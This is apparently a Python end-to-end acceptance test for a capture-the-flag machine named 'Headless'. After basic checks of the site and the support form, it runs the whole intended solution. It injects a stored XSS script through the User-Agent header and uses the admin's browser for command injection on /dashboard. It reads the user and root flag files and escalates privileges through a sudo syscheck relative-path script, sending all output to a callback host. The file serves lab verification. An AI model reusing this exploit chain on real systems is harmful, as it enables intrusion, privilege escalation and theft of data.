#!/usr/bin/env python3
"""Independent network-only acceptance for the real Headless player path."""
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit
from urllib.request import Request, urlopen
from urllib.error import HTTPError
from threading import Thread
from queue import Queue, Empty
import os
import re
import time

TARGET = os.environ.get("TARGET_URL", "http://headless-target").rstrip("/")
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]
CHALLENGE_MODE = os.environ.get("CHALLENGE_MODE", "root")
if CHALLENGE_MODE not in {"web", "root"}:
    raise SystemExit("CHALLENGE_MODE must be web or root")
CALLBACK_PORT = int(os.environ.get("CALLBACK_PORT", "9000"))
callbacks = Queue()

class Callback(BaseHTTPRequestHandler):
    def do_GET(self):
        query = parse_qs(urlsplit(self.path).query)
        stage = query.get("stage", [""])[0]
        data = query.get("data", [""])[0]
        callbacks.put((stage, data))
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, *_args):
        pass

def request(path, data=None, headers=None, timeout=12):
    req = Request(TARGET + path, data=data, headers=headers or {})
    try:
        with urlopen(req, timeout=timeout) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except HTTPError as error:
        return error.code, error.read().decode("utf-8", "replace")

def submit_report(user_agent):
    body = (
        "fname=CI&lname=Player&email=player%40example.invalid&phone=0000000000"
        "&message=%3Creview%3Eplease%3C%2Freview%3E"
    ).encode()
    headers = {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": user_agent}
    return request("/support", data=body, headers=headers)

def await_flag(stage, expected, timeout=25):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        try:
            got_stage, body = callbacks.get(timeout=max(0.1, deadline-time.monotonic()))
        except Empty:
            break
        if got_stage != stage:
            continue
        match = re.search(r"TTP\{[a-z2-7]{16}\}", body)
        assert match, f"{stage} callback did not contain a versioned Flag: {body[:600]}"
        assert match.group(0) == expected, f"{stage} Flag did not match release manifest"
        return
    raise AssertionError(f"no exact {stage} Flag callback received")

def xss_payload(stage, command):
    js = (
        "fetch('/dashboard',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},"
        "body:'date=" + command + "'})"
        ".then(r=>r.text())"
        ".then(t=>fetch('http://headless-player:" + str(CALLBACK_PORT) +
        "/?stage=" + stage + "&data='+encodeURIComponent(t)))"
    )
    return "<script>" + js + "</script>"

def main():
    server = ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), Callback)
    Thread(target=server.serve_forever, daemon=True).start()
    try:
        status, home = request("/")
        assert status == 200 and "UNDER CONSTRUCTION" in home
        status, support = request("/support")
        assert status == 200 and "Contact Support" in support
        status, denied = request("/dashboard")
        assert status == 401, f"unauthenticated dashboard should return 401, got {status}"
        print("PASS: public site, support form and dashboard access control", flush=True)

        # Normal customer support messages must be saved rather than merely
        # bouncing back to an empty form. This is separate from security reports.
        from urllib.parse import urlencode
        ordinary = urlencode({
            "fname": "Taylor", "lname": "Chen", "email": "taylor@example.invalid",
            "phone": "555-0199", "message": "Please send me an update about the website."
        }).encode()
        status, submitted = request(
            "/support", data=ordinary,
            headers={"Content-Type": "application/x-www-form-urlencoded"}
        )
        assert status == 200 and "Support request received" in submitted
        assert "Taylor Chen" in submitted and "Status:" in submitted
        match = re.search(r"Ticket reference:\s*<code>([0-9a-f]{32})</code>", submitted)
        assert match, "Normal support requests did not receive a real receipt"
        status, saved = request("/support/status/" + match.group(1))
        assert status == 200 and "Please send me an update" in saved
        status, unknown = request("/support/status/" + "f" * 32)
        assert status == 404, "Unknown support receipt was accepted"
        print("PASS: ordinary support ticket stored and retrieved by private receipt", flush=True)

        user_command = "2023-09-15%3Bcat%20%2Fhome%2Fdvir%2Fuser.txt"
        status, report = submit_report(xss_payload("user", user_command))
        assert status == 200 and "Hacking Attempt Detected" in report
        await_flag("user", EXPECTED_USER)
        print("PASS: real User-Agent stored XSS -> persistent Chromium admin session -> dashboard command injection -> exact User Flag", flush=True)
        if CHALLENGE_MODE == "web":
            print("Headless Report Review Web Challenge: PASS (stopped at the dvir User Flag)", flush=True)
            return

        root_command = (
            "2023-09-15%3Bcd%20%2Fhome%2Fdvir%2Fapp%20%26%26%20"
            "printf%20%27%25s%5Cn%27%20%27%23%21%2Fbin%2Fbash%27%20"
            "%27cat%20%2Froot%2Froot.txt%20%3E%20%2Ftmp%2Fheadless-root-proof%27%20"
            "%27chmod%200644%20%2Ftmp%2Fheadless-root-proof%27%20%3E%20initdb.sh%20%26%26%20"
            "chmod%200755%20initdb.sh%20%26%26%20sudo%20-n%20%2Fusr%2Fbin%2Fsyscheck%20%26%26%20"
            "cat%20%2Ftmp%2Fheadless-root-proof"
        )
        status, report = submit_report(xss_payload("root", root_command))
        assert status == 200 and "Hacking Attempt Detected" in report
        await_flag("root", EXPECTED_ROOT)
        print("PASS: real sudo syscheck relative-path execution as UID 0 -> exact Root Flag", flush=True)
        print("Headless single-target full player-path E2E: PASS")
    finally:
        server.shutdown()
        server.server_close()

if __name__ == "__main__":
    main()
